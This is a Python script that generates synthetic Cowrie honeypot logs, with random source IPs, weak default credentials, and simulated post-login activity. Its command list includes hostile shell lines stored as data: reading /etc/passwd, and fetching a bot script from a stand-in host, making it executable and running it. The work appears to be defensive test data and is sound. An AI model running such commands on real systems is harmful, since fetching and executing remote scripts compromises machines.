import json
import random
from datetime import datetime, timedelta

countries = ['Russia', 'China', 'Brazil', 'United States', 'India', 'Netherlands', 'Germany']
usernames = ['root', 'admin', 'ubuntu', 'test', 'user']
passwords = ['123456', 'password', 'admin', 'root', '12345678']
commands = ['whoami', 'uname -a', 'cat /etc/passwd', 'wget http://malicious.com/bot.sh', 'chmod +x bot.sh', './bot.sh']

# Generate fake data over the last 5 days
start_time = datetime.now() - timedelta(days=5)
logs = []

for i in range(500):
    ip = f"{random.randint(1, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"
    attack_time = start_time + timedelta(minutes=random.randint(1, 7200))
    timestamp = attack_time.strftime('%Y-%m-%dT%H:%M:%S.%fZ')
    
    # 1. Log the connection
    logs.append({"eventid": "cowrie.session.connect", "src_ip": ip, "timestamp": timestamp, "session": f"sess_{i}"})
    
    # 2. Log the login attempt
    is_success = random.random() > 0.90 # 10% success rate
    logs.append({
        "eventid": "cowrie.login.success" if is_success else "cowrie.login.failed",
        "src_ip": ip, "timestamp": timestamp, 
        "username": random.choice(usernames), "password": random.choice(passwords)
    })
    
    # 3. If successful, log some commands AND malware downloads
    if is_success:
        for _ in range(random.randint(1, 3)):
            logs.append({"eventid": "cowrie.command.input", "src_ip": ip, "timestamp": timestamp, "input": random.choice(commands)})
            
        # 90% chance they download a malicious file
        if random.random() > 0.10:
            logs.append({
                "eventid": "cowrie.session.file_download", 
                "src_ip": ip, 
                "timestamp": timestamp,
                "url": "http://malicious-server.com/payload.sh",
                "shasum": f"{random.getrandbits(256):064x}", # Generates a fake SHA-256 hash
                "outfile": "payload.sh"
            })

# Save to JSON file
with open('cowrie_logs.json', 'w') as f:
    for log in logs:
        f.write(json.dumps(log) + '\n')

print(f"Generated {len(logs)} log entries including malware downloads.")
